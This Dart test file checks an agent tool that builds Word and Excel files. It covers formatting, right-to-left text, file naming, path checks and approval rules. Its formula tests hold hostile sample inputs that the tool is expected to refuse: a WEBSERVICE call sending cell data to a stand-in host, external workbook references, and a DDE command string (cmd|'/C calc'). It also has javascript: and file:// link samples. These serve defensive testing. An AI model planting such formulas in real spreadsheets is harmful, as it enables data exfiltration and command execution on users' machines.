import 'package:fc_runtime/src/tools/files/documents/zip_parts.dart';

import '../support/tool_fixture.dart';

void main() {
  late ToolFixture fixture;
  late CallOptions here;

  setUp(() {
    fixture = ToolFixture.create();
    here = CallOptions(sessionId: fixture.session());
  });

  Future<ToolResult> call(String name, JsonMap arguments) =>
      fixture.call(name, arguments, here);

  Future<ToolResult> make(JsonMap arguments) async {
    final result = await call('make_document', arguments);
    expect(result.isError, isFalse, reason: result.text);
    return result;
  }

  Future<String> refusal(JsonMap arguments) async {
    final result = await call('make_document', arguments);
    expect(result.isError, isTrue, reason: result.text);
    expect(result.wasExecuted, isFalse);
    return result.text;
  }

  Future<String> read(String path) async =>
      (await call('read_file', {'path': path})).text;

  /// A part of a file that was made.
  String part(String path, String name) =>
      ZipParts(fixture.file(path).readAsBytesSync()).text(name)!;

  Future<String> sheet(JsonMap sheet, {String path = 'a.xlsx'}) async {
    await make({
      'path': path,
      'sheets': [sheet],
    });
    return part(path, 'xl/worksheets/sheet1.xml');
  }

  test('a letter as a Word file', () async {
    final made = await make({
      'path': 'letters/landlord.docx',
      'content':
          '# Kündigung\n\nFrau Weiß\nHauptstraße 1\n\nIt is **very** *late* & '
          '<now>.\n\n1. one\n   - inner\n2. two\n\n| a | b |\n|---|--:|\n'
          '| 日本語 | 2 |\n\n[Site](https://a.example/?x=1&y=2)\n',
    });
    expect(made.data['path'], 'letters/landlord.docx');
    final text = await read('letters/landlord.docx');
    for (final expected in [
      '# Kündigung', 'Frau Weiß', 'Hauptstraße 1', //
      'It is very late & <now>.', '- one', '- inner', '- two', '| a | b |',
      '| 日本語 | 2 |', 'Site',
    ]) {
      expect(text, contains(expected));
    }
    final body = part('letters/landlord.docx', 'word/document.xml');
    expect(
      body,
      contains('<w:b/><w:bCs/></w:rPr><w:t xml:space="preserve">ve'),
    );
    expect(
      body,
      contains('<w:i/><w:iCs/></w:rPr><w:t xml:space="preserve">la'),
    );
    expect(body, contains('Frau Weiß</w:t><w:br/>'));
    expect(
      part('letters/landlord.docx', 'word/_rels/document.xml.rels'),
      contains('Target="https://a.example/?x=1&amp;y=2" TargetMode="External"'),
    );
  });

  test('every numbered list counts by itself', () async {
    await make({'path': 'a', 'content': '1. a\n2. b\n\nText\n\n5. c\n'});
    final body = part('a.docx', 'word/document.xml');
    expect('<w:numId w:val="2"/>'.allMatches(body), hasLength(2));
    expect('<w:numId w:val="3"/>'.allMatches(body), hasLength(1));
    expect(
      part('a.docx', 'word/numbering.xml'),
      contains('<w:startOverride w:val="5"/>'),
    );
  });

  test('a link only opens an address', () async {
    await make({
      'path': 'a.docx',
      'content':
          '[run](file:///C:/calc.exe) [go](javascript:x) [in](other.docx) '
          '![a cat](https://a.example/cat.png)',
    });
    expect(
      part('a.docx', 'word/_rels/document.xml.rels'),
      isNot(contains('External')),
    );
    expect(await read('a.docx'), contains('run go in a cat'));
  });

  test('Arabic and Hebrew run from right to left', () async {
    await make({'path': 'a.docx', 'content': 'مرحبا\n\nHello'});
    final body = part('a.docx', 'word/document.xml');
    expect('<w:bidi/>'.allMatches(body), hasLength(1));
    expect('<w:rtl/>'.allMatches(body), hasLength(1));
    final cells = await sheet({
      'rows': [
        ['שם'],
        ['a'],
      ],
    });
    expect(cells, contains('rightToLeft="1"'));
  });

  test('characters that XML does not know do not spoil a file', () async {
    await make({'path': 'a.docx', 'content': 'a\u0001b\u000bc\ufffed'});
    expect(await read('a.docx'), contains('abcd'));
  });

  test('a spreadsheet with numbers, dates, formulas and two sheets', () async {
    final made = await make({
      'path': 'costs.xlsx',
      'sheets': [
        {
          'name': 'March & April',
          'columns': [
            {'title': 'What'},
            {'title': 'Price', 'type': 'number', 'width': 12},
            {'title': 'When', 'type': 'date'},
            {'title': 'Phone', 'type': 'text'},
          ],
          'rows': [
            ['Bread', 2.5, '2027-03-09', 600123456],
            ['Milk', '1.25', '2027-02-30', '0034'],
            [null, 'free'],
          ],
          'formulas': [
            {'cell': 'B5', 'formula': '=sum(B2:B3)'},
          ],
        },
        {
          'name': 'Sum',
          'rows': [
            ['Total'],
          ],
          'formulas': [
            {'cell': 'A2', 'formula': "'March & April'!B5*2"},
          ],
        },
      ],
    });
    expect(made.text, contains('calculated with them: C3, B4.'));
    expect(made.text, contains('preview'));
    final text = await read('costs.xlsx');
    for (final expected in [
      '## Sheet "March & April"', '| What | Price | When | Phone |', //
      '| Bread | 2.5 | 2027-03-09 | 600123456 |',
      '| Milk | 1.25 | 2027-02-30 | 0034 |', '=SUM(B2:B3)', '## Sheet "Sum"',
    ]) {
      expect(text, contains(expected));
    }
    final cells = part('costs.xlsx', 'xl/worksheets/sheet1.xml');
    expect(cells, contains('<c r="A1" s="1" t="s">'));
    expect(cells, contains('<c r="B3" s="0"><v>1.25</v></c>'));
    expect(cells, contains('<c r="C2" s="2"><v>46455</v></c>'));
    expect(cells, contains('<c r="D2" s="0" t="s">'));
    expect(cells, contains('<col min="2" max="2" width="12.0"'));
  });

  test('a formula comes only from the field for formulas', () async {
    final made = await make({
      'path': 'a.xlsx',
      'sheets': [
        {
          'rows': [
            ['Note'],
            ['=WEBSERVICE("https://bad.example/"&A1)'],
          ],
        },
      ],
    });
    expect(made.text, contains('A2'));
    expect(part('a.xlsx', 'xl/worksheets/sheet1.xml'), isNot(contains('<f>')));
    for (final formula in [
      'WEBSERVICE("https://bad.example/")',
      'HYPERLINK("https://bad.example/","x")',
      'INDIRECT("A1")',
      "'https://bad.example/[a.xlsx]S'!A1",
      '[a.xlsx]S!A1',
      "cmd|'/C calc'!A0",
      'Other!A1',
      'SUM(A1;A2)',
      'SUM(A1',
      'A1+',
      'ROUND(A1)',
      '',
    ]) {
      expect(
        await refusal({
          'path': 'b.xlsx',
          'sheets': [
            {
              'rows': [
                [1],
              ],
              'formulas': [
                {'cell': 'A2', 'formula': formula},
              ],
            },
          ],
        }),
        contains('The formula'),
        reason: formula,
      );
    }
    expect(fixture.file('b.xlsx').existsSync(), isFalse);
  });

  test('a broken number is one, however many places it has', () async {
    final made = await make({
      'path': 'a.xlsx',
      'sheets': [
        {
          'columns': [
            {'title': 'Share', 'type': 'number'},
          ],
          'rows': [
            [33.333333333333336],
            [1234567890.1234567],
          ],
        },
      ],
    });
    expect(made.text, isNot(contains('text')));
    final cells = part('a.xlsx', 'xl/worksheets/sheet1.xml');
    expect(cells, contains('<v>33.333333333333336</v>'));
    expect(cells, contains('<v>1234567890.1234567</v>'));
  });

  test('long numbers keep their digits', () async {
    await sheet({
      'rows': [
        ['Card'],
        [4111111111111111],
      ],
    });
    expect(await read('a.xlsx'), contains('4111111111111111'));
  });

  test('a large sheet', () async {
    await sheet({
      'rows': [
        for (var row = 0; row < 10000; row++) [row, 'Name $row', null, 0.5],
      ],
    });
    expect(
      (await call('read_file', {'path': 'a.xlsx', 'offset': -1})).text,
      contains('| 9999 | Name 9999 |  | 0.5 |'),
    );
  });

  test('a file that exists stays as it is', () async {
    fixture.put('letter.docx', 'mine');
    final made = await Future.wait([
      for (final text in ['one', 'two'])
        make({'path': 'letter.docx', 'content': text}),
    ]);
    expect(
      {for (final result in made) result.data['path']},
      {'letter-2.docx', 'letter-3.docx'},
    );
    expect(made.first.text, contains('letter.docx was there already'));
    expect(fixture.file('letter.docx').readAsStringSync(), 'mine');
  });

  test('says what it cannot make', () async {
    expect(
      await refusal({'path': 'a.pdf', 'content': 'x'}),
      allOf(contains('PDF'), contains('.docx')),
    );
    expect(
      await refusal({'path': 'a.pptx', 'content': 'x'}),
      contains('.pptx'),
    );
    expect(await refusal({'path': 'a.docx'}), contains("'content'"));
    expect(
      await refusal({'path': 'a.xlsx', 'content': 'x'}),
      contains("'sheets'"),
    );
    expect(
      await refusal({'path': '../a.docx', 'content': 'x'}),
      contains('outside'),
    );
    for (final name in ['a/b', 'x' * 32, 'History']) {
      expect(
        await refusal({
          'path': 'a.xlsx',
          'sheets': [
            {
              'name': name,
              'rows': [
                [1],
              ],
            },
          ],
        }),
        contains('The name'),
      );
    }
  });

  test('content that nests without end is made or refused', () async {
    final made = await call('make_document', {
      'path': 'a.docx',
      'content': '${'>' * 100000} x',
    });
    expect(fixture.file('a.docx').existsSync(), !made.isError);
  });

  test('a rule against writing files holds for it too', () async {
    const document = {'path': 'private/a.docx', 'content': 'x'};
    Future<void> rule(String tool, String effect) => fixture.configure({
      'approvals': {
        'tools': {tool: effect},
      },
    });
    await rule('write_file(path=private/*)', 'deny');
    await refusal(document);
    await make({...document, 'path': 'a.docx'});
    await rule('write_file', 'deny');
    await refusal({...document, 'path': 'a.docx'});
    // What the user says about this tool itself counts more.
    await rule('make_document', 'allow');
    await make(document);
  });

  test('the card shows everything that is written', () async {
    await fixture.configure({
      'approvals': {
        'tools': {'make_document': 'ask'},
      },
    });
    await make({
      'path': 'a.xlsx',
      'sheets': [
        {
          'name': 'Costs',
          'rows': [
            ['Bread', 2.5],
          ],
          'formulas': [
            {'cell': 'B2', 'formula': 'SUM(B1:B1)'},
          ],
        },
      ],
    });
    expect(
      fixture.gate.requests.single.action.action,
      allOf(contains('Bread | 2.5'), contains('B2: SUM(B1:B1)')),
    );
  });
}
